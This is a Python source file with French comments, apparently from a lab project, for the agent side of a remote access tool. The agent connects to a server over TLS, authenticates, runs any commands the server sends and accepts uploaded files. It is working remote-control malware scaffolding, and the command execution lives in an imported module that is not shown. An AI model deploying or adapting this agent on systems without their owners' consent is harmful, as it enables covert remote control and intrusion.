"""Point d'entrée du client RAT (agent).

Le client se connecte au serveur en TLS, s'authentifie avec la clé pré-partagée,
puis attend les commandes. Chaque ``COMMAND`` est exécutée localement et le
résultat est renvoyé en ``RESULT``. Les fichiers reçus du serveur (upload) sont
écrits dans le dossier ``downloads/``.

Lancé via ``poetry run rat-client``.
"""

from __future__ import annotations

import logging
import platform
import socket
import ssl
import uuid
from pathlib import Path

from client.context import ClientContext, ShellState
from client.dispatcher import dispatch
from shared.configuration import Config
from shared.exceptions import IncompleteFrameError, ProtocolError
from shared.files import FileReceiver, FileTransferError, IncomingFile, MAX_FILE_SIZE
from shared.messages import Message, MessageType, make_error, make_request, make_response
from shared.protocol import recv_frame, send_frame


class RATClient:
    """Agent RAT : connexion TLS, handshake et boucle COMMAND → RESULT."""

    def __init__(self, config: Config, *, client_id: str | None = None) -> None:
        self.config = config
        self.client_id = client_id or f"agent-{uuid.uuid4().hex[:8]}"
        self.log = logging.getLogger("rat.client")
        self.conn: socket.socket | None = None
        self.session_id: str | None = None
        self.output_dir = Path("downloads")
        self.shell_state = ShellState()
        self._file_receiver = FileReceiver(self.output_dir, max_size=MAX_FILE_SIZE)
        self._incoming_file: IncomingFile | None = None

    # ----- connexion ----- #

    def _build_tls_context(self) -> ssl.SSLContext:
        """Contexte TLS client : TLS 1.2+, certificat serveur de lab comme CA."""
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.minimum_version = ssl.TLSVersion.TLSv1_2
        ctx.load_verify_locations(cafile=self.config.tls_cert)
        ctx.check_hostname = False  # certificat auto-signé de lab
        return ctx

    def connect(self) -> None:
        """Établit la connexion TLS et fait le handshake (HELLO, AUTH)."""
        raw = socket.create_connection((self.config.host, self.config.port), timeout=self.config.recv_timeout)
        if self.config.tls_enabled:
            self.conn = self._build_tls_context().wrap_socket(raw, server_hostname="localhost")
        else:
            self.conn = raw
        self.conn.settimeout(self.config.idle_timeout)

        hello = self._exchange(
            make_request(MessageType.HELLO, {"platform": platform.platform()}, client_id=self.client_id)
        )
        if hello.type is not MessageType.HELLO_ACK:
            raise ConnectionError(f"handshake HELLO inattendu: {hello.type.value}")
        self.session_id = hello.payload.get("session_id")
        self.log.info("session attribuée par le serveur: %s", self.session_id)

        auth = self._exchange(
            make_request(MessageType.AUTH, {"key": self.config.auth_key}, client_id=self.client_id)
        )
        if auth.type is not MessageType.AUTH_RESULT or auth.status != "ok":
            error = (auth.error or {}).get("message", "authentification refusée")
            raise ConnectionError(f"authentification refusée: {error}")
        self.log.info(
            "agent connecté et authentifié (client %s, session %s)", self.client_id, self.session_id
        )

    def _exchange(self, msg: Message) -> Message:
        """Envoie une requête et lit la réponse (une trame)."""
        send_frame(self.conn, msg.to_json_bytes(), max_size=self.config.max_frame_size)
        return Message.from_json_bytes(recv_frame(self.conn, max_size=self.config.max_frame_size))

    # ----- boucle principale ----- #

    def serve(self) -> None:
        """Attend les messages du serveur jusqu'à la fermeture de la connexion."""
        self.output_dir.mkdir(parents=True, exist_ok=True)
        while True:
            try:
                raw = recv_frame(self.conn, max_size=self.config.max_frame_size)
            except (IncompleteFrameError, TimeoutError, socket.timeout, OSError) as exc:
                self.log.info("connexion fermée: %s", exc)
                break
            try:
                msg = Message.from_json_bytes(raw)
            except ProtocolError as exc:
                self.log.warning("trame invalide: %s", exc)
                continue
            if not self._handle(msg):
                break

    def _handle(self, msg: Message) -> bool:
        """Traite un message du serveur. Retourne False pour arrêter la boucle."""
        if msg.type is MessageType.COMMAND:
            result = dispatch(msg.payload, self._context())
            response = make_response(
                MessageType.RESULT,
                in_reply_to=msg.request_id,
                payload=result,
                session_id=self.session_id,
                client_id=self.client_id,
            )
            self._send(response)
            return True
        if msg.type in (MessageType.FILE_OFFER, MessageType.FILE_CHUNK, MessageType.FILE_DONE):
            response = self._handle_file_message(msg)
            if response is not None:
                self._send(response)
            return True
        if msg.type is MessageType.BYE:
            self.log.info("BYE reçu du serveur")
            self._exchange(make_request(MessageType.BYE, client_id=self.client_id))
            return False
        self.log.debug("message %s ignoré", msg.type.value)
        return True

    def _context(self) -> ClientContext:
        """Construit le contexte de commande (la socket est non-None en service)."""
        assert self.conn is not None
        return ClientContext(
            conn=self.conn,
            session_id=self.session_id,
            client_id=self.client_id,
            config=self.config,
            log=self.log,
            output_dir=self.output_dir,
            shell_state=self.shell_state,
        )

    def _handle_file_message(self, msg: Message) -> Message | None:
        """Réception d'un fichier du serveur (upload) : écrit sous ``output_dir``.

        Le transfert est traité comme une machine à états (OFFER → CHUNK* → DONE)
        portée par ``self._incoming_file``, avec taille et SHA-256 contrôlés par
        :class:`shared.files.FileReceiver`.
        """
        try:
            if msg.type is MessageType.FILE_OFFER:
                self._incoming_file = self._file_receiver.begin(msg.payload)
                return make_response(
                    MessageType.FILE_ACK,
                    in_reply_to=msg.request_id,
                    payload={"ready": True, "chunk_size": self._incoming_file.chunk_size},
                    session_id=self.session_id,
                )
            if self._incoming_file is None:
                return make_error(
                    in_reply_to=msg.request_id,
                    code="ERR_NO_TRANSFER",
                    message="aucun transfert en cours",
                    session_id=self.session_id,
                )
            if msg.type is MessageType.FILE_CHUNK:
                self._file_receiver.accept_chunk(self._incoming_file, msg.payload)
                return make_response(
                    MessageType.FILE_ACK,
                    in_reply_to=msg.request_id,
                    payload={
                        "index": msg.payload.get("index"),
                        "received": self._incoming_file.received_chunks,
                    },
                    session_id=self.session_id,
                )
            # FILE_DONE
            path = self._file_receiver.finish(self._incoming_file, write=True)
            size = self._incoming_file.expected_size
            self._incoming_file = None
            self.log.info("fichier reçu du serveur: %s (%s octets)", path.name, size)
            return make_response(
                MessageType.FILE_DONE,
                in_reply_to=msg.request_id,
                payload={"stored": True, "name": path.name, "size": size},
                session_id=self.session_id,
            )
        except FileTransferError as exc:
            self._incoming_file = None
            return make_error(
                in_reply_to=msg.request_id, code=exc.code, message=str(exc), session_id=self.session_id
            )

    def _send(self, msg: Message) -> None:
        """Envoie une trame sans lever en cas d'erreur réseau."""
        try:
            send_frame(self.conn, msg.to_json_bytes(), max_size=self.config.max_frame_size)
        except OSError:
            self.log.warning("échec de l'envoi")

    def close(self) -> None:
        """Ferme la connexion."""
        if self.conn is not None:
            try:
                self.conn.close()
            except OSError:
                pass
            self.conn = None


def main() -> int:
    """Point d'entrée : ``poetry run rat-client``."""
    config = Config.from_env()
    client = RATClient(config)
    try:
        client.connect()
    except (OSError, ssl.SSLError, ConnectionError) as exc:
        client.log.error("connexion au serveur impossible: %s", exc)
        return 1
    try:
        client.serve()
    except KeyboardInterrupt:
        client.log.info("arrêt demandé (Ctrl-C)")
    finally:
        client.close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
